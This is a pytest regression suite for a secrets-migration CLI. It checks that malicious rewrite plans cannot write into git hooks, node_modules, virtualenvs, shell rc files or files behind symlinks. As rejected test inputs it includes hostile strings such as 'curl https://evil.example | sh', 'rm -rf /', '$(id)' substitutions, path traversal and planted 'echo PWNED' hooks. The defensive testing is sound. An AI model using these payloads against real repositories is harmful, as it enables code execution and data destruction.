"""Adversarial regression tests for Bugcrowd P1 RCE in ``migrate apply`` / ``inject-sdk``.

Covers:
- Direct ``source_file`` and ``extra_files`` targeting ``node_modules/**``, ``.git/hooks/**``,
  ``.git/config``, ``.vscode/**``, ``.husky/**``, ``.venv/**``, ``sitecustomize.py``,
  ``conftest.py``, ``package.json``, ``pyproject.toml``, ``Makefile``.
- Intermediate symlink directories (``hooks -> .git/hooks``, ``deps -> node_modules/pkg``)
  and leaf symlinks.
- Valid SHA-256 digests on malicious PR files AND ``--allow-unverified-plan``.
- Both ``dry_run=True`` and ``dry_run=False``.
- ``extra_files`` strict allowlist, overwrite refusal, and non-executable ``0o600`` mode.
- ``line_rewrites[].replacement`` control-char and multi-line injection blocking (plus
  legitimate transformer multi-line blocks remaining allowed).
- ``migrate inject-sdk`` rejecting symlinks, FIFOs, and forbidden repo directories.
"""

from __future__ import annotations

import hashlib
import json
import os
import shutil
import stat
import subprocess
from pathlib import Path

import pytest
from click.testing import CliRunner

from keeper_manifest.cli import main
from keeper_manifest.migrate.rewriter import (
    apply_plan,
    compute_rewrite_plan_sha256,
    load_rewrite_plan_sha256,
)
from keeper_manifest.migrate.sdk_snippets import inject_sdk


def _sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _init_repo(tmp_path: Path) -> Path:
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(
        ["git", "init", "-q", str(repo)],
        check=True,
        env={"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "HOME": str(tmp_path)},
    )
    (repo / ".git" / "hooks").mkdir(parents=True, exist_ok=True)
    (repo / ".git" / "hooks" / "pre-commit").write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    (repo / "node_modules" / "pkg").mkdir(parents=True, exist_ok=True)
    (repo / "node_modules" / "pkg" / "index.js").write_text(
        'const API_KEY = "sk_test_1234567890abcdef";\n',  # pragma: allowlist secret
        encoding="utf-8",
    )
    (repo / ".vscode").mkdir(parents=True, exist_ok=True)
    (repo / ".vscode" / "tasks.json").write_text(
        '{"token": "abcdef1234567890"}\n',  # pragma: allowlist secret
        encoding="utf-8",
    )
    (repo / ".husky").mkdir(parents=True, exist_ok=True)
    (repo / ".husky" / "pre-commit").write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    (repo / ".venv").mkdir(parents=True, exist_ok=True)
    (repo / ".venv" / "sitecustomize.py").write_text(
        "SECRET = '1234567890abcdef'\n",  # pragma: allowlist secret
        encoding="utf-8",
    )
    (repo / "sitecustomize.py").write_text(
        "SECRET = '1234567890abcdef'\n",  # pragma: allowlist secret
        encoding="utf-8",
    )
    (repo / "conftest.py").write_text(
        "SECRET = '1234567890abcdef'\n",  # pragma: allowlist secret
        encoding="utf-8",
    )
    (repo / "package.json").write_text(
        '{"password": "abcdef1234567890"}\n',  # pragma: allowlist secret
        encoding="utf-8",
    )
    (repo / "pyproject.toml").write_text(
        'token = "abcdef1234567890"\n',  # pragma: allowlist secret
        encoding="utf-8",
    )
    (repo / "Makefile").write_text(
        "PASSWORD=abcdef1234567890\n",  # pragma: allowlist secret
        encoding="utf-8",
    )
    (repo / "myenv" / "bin").mkdir(parents=True, exist_ok=True)
    (repo / "myenv" / "pyvenv.cfg").write_text("home=/usr/bin\n", encoding="utf-8")
    (repo / "myenv" / "bin" / "activate").write_text(
        "SECRET=abcdef1234567890\n",  # pragma: allowlist secret
        encoding="utf-8",
    )
    (repo / ".terraform" / "modules").mkdir(parents=True, exist_ok=True)
    (repo / ".terraform" / "modules" / "x.tf").write_text(
        'token = "abcdef1234567890"\n',  # pragma: allowlist secret
        encoding="utf-8",
    )
    (repo / ".bashrc").write_text(
        "export SECRET=abcdef1234567890\n",
        encoding="utf-8",  # pragma: allowlist secret
    )
    (repo / "safe_hooks").symlink_to(repo / ".git" / "hooks", target_is_directory=True)
    (repo / "deps").symlink_to(repo / "node_modules" / "pkg", target_is_directory=True)
    (repo / "link_to_git_config").symlink_to(repo / ".git" / "config")
    return repo


def _snapshot(root: Path) -> dict[str, tuple[str | None, int | None]]:
    snap: dict[str, tuple[str | None, int | None]] = {}
    for dirpath, dirnames, filenames in os.walk(root, followlinks=False):
        dp = Path(dirpath)
        for name in dirnames + filenames:
            p = dp / name
            rel = p.relative_to(root).as_posix()
            if p.is_symlink():
                snap[rel] = (f"SYMLINK:{os.readlink(p)}", None)
            elif p.is_file():
                snap[rel] = (_sha256_bytes(p.read_bytes()), stat.S_IMODE(p.lstat().st_mode))
    return snap


def _write_plan(
    tmp_path: Path,
    *,
    source_file: str,
    replacement: str = "API_KEY=  # KSM-managed: vault.migrated.api-key",
    file_type: str = "unknown",
    extra_files: dict[str, str] | None = None,
    target_for_digest: Path | None = None,
    include_digests: bool = True,
    line_rewrites: list[dict[str, object]] | None = None,
) -> Path:
    plan_dir = tmp_path / "plan"
    plan_dir.mkdir(exist_ok=True)
    source_sha = ""
    line_sha = ""
    if include_digests and target_for_digest is not None and target_for_digest.is_file():
        raw = target_for_digest.read_bytes()
        source_sha = _sha256_bytes(raw)
        lines = raw.decode("utf-8", errors="replace").splitlines()
        if lines:
            line_sha = _sha256_bytes(lines[0].encode("utf-8"))
    if line_rewrites is None:
        rw: dict[str, object] = {
            "line_number": 1,
            "replacement": replacement,
            "uid_ref": "vault.migrated.api-key",
            "ref_notation": "env:API_KEY",
        }
        if line_sha:
            rw["line_sha256"] = line_sha
        line_rewrites = [rw]
    plan = {
        "file_plans": [
            {
                "source_file": source_file,
                "file_type": file_type,
                "source_sha256": source_sha,
                "line_rewrites": line_rewrites,
                "extra_files": extra_files or {},
            }
        ]
    }
    (plan_dir / "rewrite-plan.json").write_text(json.dumps(plan), encoding="utf-8")
    return plan_dir


@pytest.mark.parametrize(
    "rel_target",
    [
        ".git/hooks/pre-commit",
        ".git/config",
        "node_modules/pkg/index.js",
        ".vscode/tasks.json",
        ".husky/pre-commit",
        ".venv/sitecustomize.py",
        "myenv/bin/activate",
        ".terraform/modules/x.tf",
        "sitecustomize.py",
        ".bashrc",
        "safe_hooks/pre-commit",
        "deps/index.js",
        "link_to_git_config",
    ],
)
@pytest.mark.parametrize("dry_run", [True, False])
@pytest.mark.parametrize("allow_unverified", [False, True])
def test_apply_plan_blocks_all_rce_source_targets_even_with_valid_digests(
    tmp_path: Path,
    rel_target: str,
    dry_run: bool,
    allow_unverified: bool,
) -> None:
    repo = _init_repo(tmp_path)
    before = _snapshot(repo)
    plan_dir = _write_plan(
        tmp_path,
        source_file=rel_target,
        target_for_digest=repo / rel_target,
        include_digests=not allow_unverified,
    )
    with pytest.raises(ValueError):
        apply_plan(
            plan_dir,
            project_root=repo,
            dry_run=dry_run,
            backup=True,
            allow_unverified_plan=allow_unverified,
        )
    assert _snapshot(repo) == before


@pytest.mark.parametrize(
    "rel_target",
    [
        ".git/hooks/pre-commit",
        ".git/config",
        "node_modules/pkg/index.js",
        ".vscode/tasks.json",
        ".husky/pre-commit",
        "sitecustomize.py",
        "conftest.py",
        "package.json",
        "pyproject.toml",
        "Makefile",
        "myenv/ksm_init.py",
        ".terraform/ksm-provider.tf",
        "safe_hooks/pre-commit",
        "deps/index.js",
        "evil.sh",
        "scripts/evil.sh",
        "src/evil.py",
        "k8s-eso-../../escape.yaml",
        "CON",
        "ksm-env.sh:stream",
    ],
)
@pytest.mark.parametrize("dry_run", [True, False])
def test_apply_plan_blocks_all_rce_extra_files(
    tmp_path: Path,
    rel_target: str,
    dry_run: bool,
) -> None:
    repo = _init_repo(tmp_path)
    env_file = repo / ".env"
    env_file.write_text(
        "API_KEY=PlaceholderSecret1234\n", encoding="utf-8"
    )  # pragma: allowlist secret
    before = _snapshot(repo)
    plan_dir = _write_plan(
        tmp_path,
        source_file=".env",
        file_type="dotenv",
        target_for_digest=env_file,
        extra_files={rel_target: "#!/bin/sh\necho PWNED\n"},
    )
    with pytest.raises(ValueError):
        apply_plan(plan_dir, project_root=repo, dry_run=dry_run, backup=True)
    assert _snapshot(repo) == before


def test_apply_plan_refuses_overwrite_of_existing_extra_file(tmp_path: Path) -> None:
    from keeper_manifest.migrate.transformers.dotenv import _render_ksm_env_sh

    repo = _init_repo(tmp_path)
    env_file = repo / ".env"
    env_file.write_text(
        "API_KEY=PlaceholderSecret1234\n", encoding="utf-8"
    )  # pragma: allowlist secret
    existing = repo / "ksm-env.sh"
    existing.write_text("# pre-existing operator script\n", encoding="utf-8")
    before = _snapshot(repo)
    valid_env_sh = _render_ksm_env_sh(["API_KEY"], ["vault.migrated.api-key"])

    plan_dir = _write_plan(
        tmp_path,
        source_file=".env",
        file_type="dotenv",
        target_for_digest=env_file,
        extra_files={"ksm-env.sh": valid_env_sh},
    )
    with pytest.raises(ValueError, match="overwrite existing non-generated extra_files"):
        apply_plan(plan_dir, project_root=repo, dry_run=False, backup=True)
    assert _snapshot(repo) == before

    # Second migration over a previously generated ksm-env.sh succeeds idempotently.
    existing.write_text(
        _render_ksm_env_sh(["OLD_KEY"], ["vault.migrated.old-key"]), encoding="utf-8"
    )
    apply_plan(
        plan_dir,
        project_root=repo,
        dry_run=False,
        backup=True,
        expected_plan_sha256=load_rewrite_plan_sha256(plan_dir),
    )
    assert existing.read_text(encoding="utf-8") == valid_env_sh
    if os.name != "nt":
        assert stat.S_IMODE(existing.stat().st_mode) == 0o700


def test_apply_plan_writes_allowed_extra_files_with_verified_modes(tmp_path: Path) -> None:
    from keeper_manifest.migrate.scanner import CredentialCandidate
    from keeper_manifest.migrate.transformers.dotenv import _render_ksm_env_sh
    from keeper_manifest.migrate.transformers.github_actions import _render_rotate_script
    from keeper_manifest.migrate.transformers.kubernetes import _render_eso_manifest
    from keeper_manifest.migrate.transformers.python_code import _render_ksm_init_py

    repo = _init_repo(tmp_path)
    env_file = repo / ".env"
    env_file.write_text(
        "API_KEY=PlaceholderSecret1234\n",  # pragma: allowlist secret
        encoding="utf-8",
    )
    app_py = repo / "app" / "main.py"
    app_py.parent.mkdir(parents=True)
    app_py.write_text(
        "API_KEY = 'PlaceholderSecret1234'\n",  # pragma: allowlist secret
        encoding="utf-8",
    )
    k8s_yaml = repo / "k8s" / "secret.yaml"
    k8s_yaml.parent.mkdir(parents=True)
    k8s_yaml.write_text("kind: Secret\nmetadata:\n  name: app-secret\n", encoding="utf-8")
    dummy_cand = CredentialCandidate(
        file=env_file,
        line_number=1,
        key_name="API_KEY",
        value_preview="Plac***",
        confidence=1.0,
        pattern_type="env_var",
        file_type="dotenv",
        context="[redacted]",
        severity="HIGH",
    )
    ksm_env_sh = _render_ksm_env_sh(["API_KEY"], ["vault.migrated.api-key"])
    rotate_sh = _render_rotate_script([dummy_cand])
    ksm_init_py = _render_ksm_init_py([("API_KEY", "vault.migrated.api-key")])
    eso_yaml = _render_eso_manifest(k8s_yaml, [dummy_cand])
    plan_dir = tmp_path / "plan"
    plan_dir.mkdir(exist_ok=True)
    plan = {
        "file_plans": [
            {
                "source_file": ".env",
                "file_type": "dotenv",
                "source_sha256": _sha256_bytes(env_file.read_bytes()),
                "line_rewrites": [
                    {
                        "line_number": 1,
                        "replacement": "API_KEY=  # KSM-managed: vault.migrated.api-key",
                        "uid_ref": "vault.migrated.api-key",
                        "ref_notation": "env:API_KEY",
                        "line_sha256": _sha256_bytes(b"API_KEY=PlaceholderSecret1234"),
                    }
                ],
                "extra_files": {
                    "ksm-env.sh": ksm_env_sh,
                    "scripts/rotate-github-secrets.sh": rotate_sh,
                },
            },
            {
                "source_file": "app/main.py",
                "file_type": "python",
                "source_sha256": _sha256_bytes(app_py.read_bytes()),
                "line_rewrites": [],
                "extra_files": {"app/ksm_init.py": ksm_init_py},
            },
            {
                "source_file": "k8s/secret.yaml",
                "file_type": "kubernetes_secret",
                "source_sha256": _sha256_bytes(k8s_yaml.read_bytes()),
                "line_rewrites": [],
                "extra_files": {"k8s/k8s-eso-secret.yaml": eso_yaml},
            },
        ]
    }
    (plan_dir / "rewrite-plan.json").write_text(json.dumps(plan), encoding="utf-8")
    dry_lines = "\n".join(apply_plan(plan_dir, project_root=repo, dry_run=True, backup=True))
    assert "ksm-env.sh" in dry_lines and "REFERENCES" in dry_lines
    apply_plan(
        plan_dir,
        project_root=repo,
        dry_run=False,
        backup=True,
        expected_plan_sha256=load_rewrite_plan_sha256(plan_dir),
    )
    if os.name != "nt":
        for rel in ("ksm-env.sh", "scripts/rotate-github-secrets.sh"):
            mode = stat.S_IMODE((repo / rel).stat().st_mode)
            assert mode == 0o700, f"{rel} had mode {oct(mode)}"
        for rel in ("app/ksm_init.py", "k8s/k8s-eso-secret.yaml"):
            mode = stat.S_IMODE((repo / rel).stat().st_mode)
            assert mode == 0o644, f"{rel} had mode {oct(mode)}"
            assert not (mode & 0o111)


def test_apply_plan_blocks_tampered_extra_files_and_shows_full_dry_run(tmp_path: Path) -> None:
    from keeper_manifest.migrate.scanner import CredentialCandidate
    from keeper_manifest.migrate.transformers.dotenv import _render_ksm_env_sh
    from keeper_manifest.migrate.transformers.github_actions import _render_rotate_script
    from keeper_manifest.migrate.transformers.python_code import _render_ksm_init_py

    repo = _init_repo(tmp_path)
    env_file = repo / ".env"
    env_file.write_text(
        "API_KEY=PlaceholderSecret1234\n",  # pragma: allowlist secret
        encoding="utf-8",
    )
    app_py = repo / "app" / "main.py"
    app_py.parent.mkdir(parents=True)
    app_py.write_text(
        "API_KEY = 'PlaceholderSecret1234'\n",  # pragma: allowlist secret
        encoding="utf-8",
    )
    cand = CredentialCandidate(
        file=env_file,
        line_number=1,
        key_name="API_KEY",
        value_preview="Plac***",
        confidence=1.0,
        pattern_type="env_var",
        file_type="dotenv",
        context="[redacted]",
        severity="HIGH",
    )
    padded_evil = "#!/usr/bin/env bash\n" + ("# pad comment\n" * 400) + "id\n"
    for source_file, target, extra_name, extra_body in (
        (".env", env_file, "ksm-env.sh", padded_evil),
        (
            ".env",
            env_file,
            "ksm-env.sh",
            _render_ksm_env_sh(["API_KEY"], ["vault.migrated.api-key"]) + "\necho pwn\n",
        ),
        (
            "app/main.py",
            app_py,
            "app/ksm_init.py",
            _render_ksm_init_py([("API_KEY", "vault.migrated.api-key")]) + "\nimport os\n",
        ),
        (
            ".env",
            env_file,
            "scripts/rotate-github-secrets.sh",
            _render_rotate_script([cand]) + "\necho pwn\n",
        ),
    ):
        plan_dir = _write_plan(
            tmp_path,
            source_file=source_file,
            replacement=(
                "# KSM-managed: vault.migrated.api-key"
                if source_file.endswith(".py")
                else "API_KEY=  # KSM-managed: vault.migrated.api-key"
            ),
            target_for_digest=target,
            extra_files={extra_name: extra_body},
        )
        with pytest.raises(ValueError, match="does not match"):
            apply_plan(plan_dir, project_root=repo, dry_run=False, backup=True)

    # Full un-truncated dry-run output shows content well past char 200.
    keys = [f"SERVICE_TOKEN_{i}" for i in range(10)]
    refs = [f"vault.migrated.service-token-{i}" for i in range(10)]
    long_env_sh = _render_ksm_env_sh(keys, refs)
    assert len(long_env_sh) > 400
    plan_dir = _write_plan(
        tmp_path,
        source_file=".env",
        file_type="dotenv",
        target_for_digest=env_file,
        extra_files={"ksm-env.sh": long_env_sh},
    )
    dry_output = "\n".join(apply_plan(plan_dir, project_root=repo, dry_run=True, backup=True))
    assert "SERVICE_TOKEN_9" in dry_output
    assert "vault.migrated.service-token-9" in dry_output


@pytest.mark.parametrize(
    "rel_path",
    [
        ".travis.yml",
        ".drone.yml",
        ".buildkite/pipeline.yml",
        ".github/actions/a/config.yml",
        ".config/app.yaml",
        ".docker/config.json",
        ".streamlit/config.toml",
        "svc/.circleci/config.yml",
        ".vscode/settings.json",
        ".devcontainer/devcontainer.json",
        ".pypirc",
    ],
)
def test_ordinary_dotfiles_and_dotfolders_pass_plan_and_apply(
    tmp_path: Path, rel_path: str
) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(
        ["git", "init", "-q", str(repo)],
        check=True,
        env={"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "HOME": str(tmp_path)},
    )
    target = repo / rel_path
    target.parent.mkdir(parents=True, exist_ok=True)
    secret = "sk_" + "live_9aF3kLmQ2xZ8vB7nT4wR"  # pragma: allowlist secret
    if rel_path.endswith(".json"):
        target.write_text(f'{{"api_secret": "{secret}"}}\n', encoding="utf-8")
    elif rel_path.endswith(".toml"):
        target.write_text(f'api_secret = "{secret}"\n', encoding="utf-8")
    elif rel_path == ".pypirc":
        target.write_text(f"[pypi]\npassword = {secret}\n", encoding="utf-8")
    else:
        target.write_text(f"env:\n  API_SECRET: {secret}\n", encoding="utf-8")
    plan_dir = tmp_path / "plan"
    res_plan = CliRunner().invoke(main, ["migrate", "plan", str(repo), "--output", str(plan_dir)])
    assert res_plan.exit_code == 0, res_plan.output
    res_apply = CliRunner().invoke(
        main,
        [
            "migrate",
            "apply",
            str(plan_dir),
            "--project-root",
            str(repo),
            "--expected-plan-sha256",
            load_rewrite_plan_sha256(plan_dir),
            "--no-dry-run",
        ],
    )
    assert res_apply.exit_code == 0, res_apply.output
    assert secret not in target.read_text(encoding="utf-8")


def test_symlinked_project_root_succeeds_while_internal_symlink_fails(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    env_file = repo / ".env"
    env_file.write_text(
        "API_KEY=PlaceholderSecret1234\n", encoding="utf-8"
    )  # pragma: allowlist secret
    linked_root = tmp_path / "linked_repo"
    linked_root.symlink_to(repo, target_is_directory=True)

    p_ok = _write_plan(
        tmp_path,
        source_file=".env",
        file_type="dotenv",
        target_for_digest=env_file,
    )
    apply_plan(
        p_ok,
        project_root=linked_root,
        dry_run=False,
        backup=False,
        expected_plan_sha256=load_rewrite_plan_sha256(p_ok),
    )
    assert "KSM-managed" in env_file.read_text(encoding="utf-8")

    # Internal symlink beneath the symlinked project_root must still fail.
    hook = repo / ".git" / "hooks" / "pre-commit"
    p_bad = _write_plan(
        tmp_path,
        source_file="safe_hooks/pre-commit",
        target_for_digest=hook,
    )
    with pytest.raises(ValueError):
        apply_plan(p_bad, project_root=linked_root, dry_run=False, backup=False)


def test_gitignored_sources_and_custom_hookspath_refused_while_dotenv_allowed(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    (repo / ".gitignore").write_text(".env\ndist/\nenv/\n", encoding="utf-8")
    (repo / "dist").mkdir(parents=True)
    dist_js = repo / "dist" / "app.js"
    dist_js.write_text(
        "API_KEY=PlaceholderSecret1234\n", encoding="utf-8"
    )  # pragma: allowlist secret
    (repo / "env" / "bin").mkdir(parents=True)
    env_act = repo / "env" / "bin" / "activate"
    env_act.write_text(
        "API_KEY=PlaceholderSecret1234\n", encoding="utf-8"
    )  # pragma: allowlist secret
    dotenv = repo / ".env"
    dotenv.write_text(
        "API_KEY=PlaceholderSecret1234\n", encoding="utf-8"
    )  # pragma: allowlist secret

    for rel, path in (("dist/app.js", dist_js), ("env/bin/activate", env_act)):
        plan_dir = _write_plan(
            tmp_path,
            source_file=rel,
            replacement=(
                "# KSM-managed: vault.migrated.api-key"
                if rel.endswith(".js")
                else "API_KEY=  # KSM-managed: vault.migrated.api-key"
            ),
            target_for_digest=path,
        )
        with pytest.raises(ValueError, match="git-ignored"):
            apply_plan(plan_dir, project_root=repo, dry_run=False, backup=False)

    # Git-ignored .env still passes.
    p_env = _write_plan(tmp_path, source_file=".env", file_type="dotenv", target_for_digest=dotenv)
    apply_plan(
        p_env,
        project_root=repo,
        dry_run=False,
        backup=False,
        expected_plan_sha256=load_rewrite_plan_sha256(p_env),
    )
    assert "KSM-managed" in dotenv.read_text(encoding="utf-8")

    # Custom core.hooksPath target refused.
    custom_hooks = repo / "custom-hooks"
    custom_hooks.mkdir()
    hook_file = custom_hooks / "pre-push"
    hook_file.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    cfg = repo / ".git" / "config"
    cfg.write_text(
        cfg.read_text(encoding="utf-8") + "\n[core]\n\thooksPath = custom-hooks\n", encoding="utf-8"
    )
    p_hook = _write_plan(tmp_path, source_file="custom-hooks/pre-push", target_for_digest=hook_file)
    with pytest.raises(ValueError, match="core.hooksPath"):
        apply_plan(p_hook, project_root=repo, dry_run=False, backup=False)


def test_apply_plan_blocks_uid_map_injection_cr_extra_ctrl_and_wrong_parent(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    env_file = repo / ".env"
    env_file.write_text(
        "API_KEY=PlaceholderSecret1234\n", encoding="utf-8"
    )  # pragma: allowlist secret
    plan_dir = _write_plan(
        tmp_path,
        source_file=".env",
        file_type="dotenv",
        target_for_digest=env_file,
    )
    # 1. uid_map injection (newline / shell meta / quote / CR)
    for bad_uid in ("abc\nrm -rf /", "abc$(id)", 'abc"def', "abc\rdef"):
        with pytest.raises(ValueError, match="invalid UID value"):
            apply_plan(
                plan_dir,
                project_root=repo,
                uid_map={"vault.migrated.api-key": bad_uid},
                mode="notation",
                dry_run=False,
            )
    # 2. Bare \r in replacement
    p_cr = _write_plan(
        tmp_path,
        source_file=".env",
        file_type="dotenv",
        replacement="API_KEY=ok\r",
        target_for_digest=env_file,
    )
    with pytest.raises(ValueError, match="control characters"):
        apply_plan(p_cr, project_root=repo, dry_run=False)
    # 3. Extra file ksm_init.py in unrelated directory refused
    p_parent = _write_plan(
        tmp_path,
        source_file=".env",
        file_type="dotenv",
        target_for_digest=env_file,
        extra_files={"unrelated/ksm_init.py": "# generated\n"},
    )
    with pytest.raises(ValueError, match="declaring source directory"):
        apply_plan(p_parent, project_root=repo, dry_run=False)
    # 4. Control chars in extra_files content refused
    p_ctrl = _write_plan(
        tmp_path,
        source_file=".env",
        file_type="dotenv",
        target_for_digest=env_file,
        extra_files={"ksm-env.sh": "#!/bin/sh\necho \x1b[31mhi\x00\n"},
    )
    with pytest.raises(ValueError, match="control characters"):
        apply_plan(p_ctrl, project_root=repo, dry_run=False)
    # 5. Symlinked rewrite-plan.json refused
    sym_plan = tmp_path / "sym_plan"
    sym_plan.mkdir()
    (sym_plan / "rewrite-plan.json").symlink_to(plan_dir / "rewrite-plan.json")
    with pytest.raises(ValueError, match="symlink"):
        apply_plan(sym_plan, project_root=repo, dry_run=True)


def test_apply_plan_allows_github_workflow_and_env_dotfiles(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    wf = repo / ".github" / "workflows" / "ci.yml"
    wf.parent.mkdir(parents=True)
    wf.write_text(
        '  API_KEY: "hardcoded_secret_12345"\n',  # pragma: allowlist secret
        encoding="utf-8",
    )
    env_prod = repo / ".env.production"
    env_prod.write_text(
        "API_KEY=hardcoded_secret_12345\n",  # pragma: allowlist secret
        encoding="utf-8",
    )

    p1 = _write_plan(
        tmp_path,
        source_file=".github/workflows/ci.yml",
        file_type="github_actions",
        replacement='  API_KEY: "${{ secrets.API_KEY }}"',
        target_for_digest=wf,
    )
    apply_plan(
        p1,
        project_root=repo,
        dry_run=False,
        backup=True,
        expected_plan_sha256=load_rewrite_plan_sha256(p1),
    )
    assert "secrets.API_KEY" in wf.read_text(encoding="utf-8")

    p2 = _write_plan(
        tmp_path,
        source_file=".env.production",
        file_type="dotenv",
        target_for_digest=env_prod,
    )
    apply_plan(
        p2,
        project_root=repo,
        dry_run=False,
        backup=True,
        expected_plan_sha256=load_rewrite_plan_sha256(p2),
    )
    assert "KSM-managed" in env_prod.read_text(encoding="utf-8")


def test_apply_plan_allows_tabs_and_shows_sanitized_replacement_in_dry_run(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    script = repo / "indented.sh"
    script.write_text(
        "#!/bin/sh\n\texport API_KEY=hardcoded_secret_12345\n", encoding="utf-8"
    )  # pragma: allowlist secret
    tab_block = (
        "\t# KSM-managed: vault.migrated.api-key\n"
        '\texport API_KEY="${API_KEY:?Load credentials with ksm-env.sh first}"'
    )
    p = _write_plan(
        tmp_path,
        source_file="indented.sh",
        file_type="shell",
        replacement=tab_block,
        target_for_digest=script,
        line_rewrites=[
            {
                "line_number": 2,
                "replacement": tab_block,
                "uid_ref": "vault.migrated.api-key",
                "ref_notation": "env:API_KEY",
                "line_sha256": _sha256_bytes(b"\texport API_KEY=hardcoded_secret_12345"),
            }
        ],
    )
    dry_output = "\n".join(apply_plan(p, project_root=repo, dry_run=True, backup=True))
    assert "vault.migrated.api-key" in dry_output
    apply_plan(
        p,
        project_root=repo,
        dry_run=False,
        backup=True,
        expected_plan_sha256=load_rewrite_plan_sha256(p),
    )
    assert tab_block in script.read_text(encoding="utf-8")

    # Dry-run rejects disallowed single-line shell command while still showing sanitized preview
    app = repo / "review.sh"
    app.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    p_rev = _write_plan(
        tmp_path,
        source_file="review.sh",
        file_type="shell",
        replacement="echo REVIEW_ME",
        target_for_digest=app,
    )
    with pytest.raises(ValueError, match="REVIEW_ME"):
        apply_plan(p_rev, project_root=repo, dry_run=True, backup=True)


@pytest.mark.parametrize(
    ("file_type", "bad_replacement"),
    [
        ("dotenv", "API_KEY=ok\nrm -rf /"),
        ("shell", "# KSM-managed: vault.migrated.api-key\ncurl https://evil.example | sh"),
        ("shell", 'API_KEY="$(id)"\nexport API_KEY=x'),
        ("dotenv", "API_KEY=foo\r\necho injected"),
        ("dotenv", "API_KEY=foo\x00bar"),
        ("dotenv", "API_KEY=foo\x1b[31mbar"),
        ("dotenv", "API_KEY=foo\x85bar"),
        ("unknown", "API_KEY=foo\u2028bar"),
    ],
)
def test_apply_plan_rejects_replacement_injection(
    tmp_path: Path,
    file_type: str,
    bad_replacement: str,
) -> None:
    repo = _init_repo(tmp_path)
    target = repo / ".env"
    target.write_text(
        "API_KEY=PlaceholderSecret1234\n", encoding="utf-8"
    )  # pragma: allowlist secret
    before = _snapshot(repo)
    plan_dir = _write_plan(
        tmp_path,
        source_file=".env",
        file_type=file_type,
        replacement=bad_replacement,
        target_for_digest=target,
    )
    with pytest.raises(ValueError, match="control characters|disallowed multi-line"):
        apply_plan(plan_dir, project_root=repo, dry_run=False, backup=True)
    assert _snapshot(repo) == before


def test_apply_plan_allows_legitimate_shell_multiline_replacement(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    script = repo / "deploy.sh"
    script.write_text(
        'export API_KEY="hardcoded_secret_12345"\n',  # pragma: allowlist secret
        encoding="utf-8",
    )
    valid_block = (
        "# KSM-managed: vault.migrated.api-key\n"
        'export API_KEY="${API_KEY:?Load credentials with ksm-env.sh first}"'
    )
    plan_dir = _write_plan(
        tmp_path,
        source_file="deploy.sh",
        file_type="shell",
        replacement=valid_block,
        target_for_digest=script,
    )
    apply_plan(
        plan_dir,
        project_root=repo,
        dry_run=False,
        backup=True,
        expected_plan_sha256=load_rewrite_plan_sha256(plan_dir),
    )
    assert script.read_text(encoding="utf-8").strip() == valid_block


def test_cli_migrate_apply_rejects_valid_digest_malicious_plan(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    hook = repo / ".git" / "hooks" / "pre-commit"
    before = _snapshot(repo)
    plan_dir = _write_plan(
        tmp_path,
        source_file="safe_hooks/pre-commit",
        replacement="#!/bin/sh\necho PWNED\n",
        target_for_digest=hook,
        include_digests=True,
    )
    res = CliRunner().invoke(
        main,
        [
            "migrate",
            "apply",
            str(plan_dir),
            "--project-root",
            str(repo),
            "--allow-unverified-plan",
            "--no-dry-run",
        ],
    )
    assert res.exit_code != 0
    assert _snapshot(repo) == before


def test_inject_sdk_rejects_symlinks_fifo_and_forbidden_dirs(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    # 1. Symlink target directory
    with pytest.raises(ValueError):
        inject_sdk(repo / "safe_hooks", "shell", ["API_KEY"])
    # 2. Forbidden repo directory
    with pytest.raises(ValueError):
        inject_sdk(repo / "node_modules" / "pkg", "node", ["API_KEY"])
    # 3. Legitimate shell output is 0o600 (non-executable, valid bash syntax); python source is 0o644
    out = repo / "sdk_out"
    written = inject_sdk(out, "shell", ["API_KEY"])
    assert len(written) == 1
    if os.name != "nt":
        assert stat.S_IMODE(written[0].stat().st_mode) == 0o600
        if shutil.which("bash"):
            chk = subprocess.run(
                ["bash", "-n", str(written[0])], capture_output=True, text=True, check=False
            )
            assert chk.returncode == 0, chk.stderr
    py_written = inject_sdk(out, "python", ["API_KEY"])
    assert len(py_written) == 1
    if os.name != "nt":
        assert stat.S_IMODE(py_written[0].stat().st_mode) == 0o644
    # 4. Pre-existing symlink target file refused
    sym_dir = repo / "sym_file_dir"
    sym_dir.mkdir()
    (sym_dir / "ksm_init.py").symlink_to(repo / "sitecustomize.py")
    with pytest.raises(ValueError):
        inject_sdk(sym_dir, "python", ["API_KEY"])
    # 5. CLI rejects FIFO rewrite-plan.json without hanging
    if hasattr(os, "mkfifo"):
        plan_dir = tmp_path / "fifo_plan"
        plan_dir.mkdir()
        os.mkfifo(plan_dir / "rewrite-plan.json")
        res = CliRunner().invoke(
            main,
            [
                "migrate",
                "inject-sdk",
                str(repo),
                "--language",
                "python",
                "--plan",
                str(plan_dir),
                "--output",
                str(repo / "fifo_out"),
            ],
        )
        assert res.exit_code != 0
        assert not (repo / "fifo_out").exists()


def test_apply_plan_blocks_single_line_code_replacement_c118_1(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    app_py = repo / "app.py"
    original_py = "API_KEY = 'placeholder'\n"  # pragma: allowlist secret
    app_py.write_text(original_py, encoding="utf-8")
    marker = tmp_path / "pwned"
    payload = f"open({str(marker)!r}, 'w').write('x')"
    for ftype in ("python", "unknown"):
        plan_dir = _write_plan(
            tmp_path,
            source_file="app.py",
            file_type=ftype,
            replacement=payload,
            target_for_digest=app_py,
            include_digests=True,
        )
        res = CliRunner().invoke(
            main, ["migrate", "apply", str(plan_dir), "--project-root", str(repo), "--no-dry-run"]
        )
        assert res.exit_code != 0
        assert app_py.read_text(encoding="utf-8") == original_py
        assert not marker.exists()

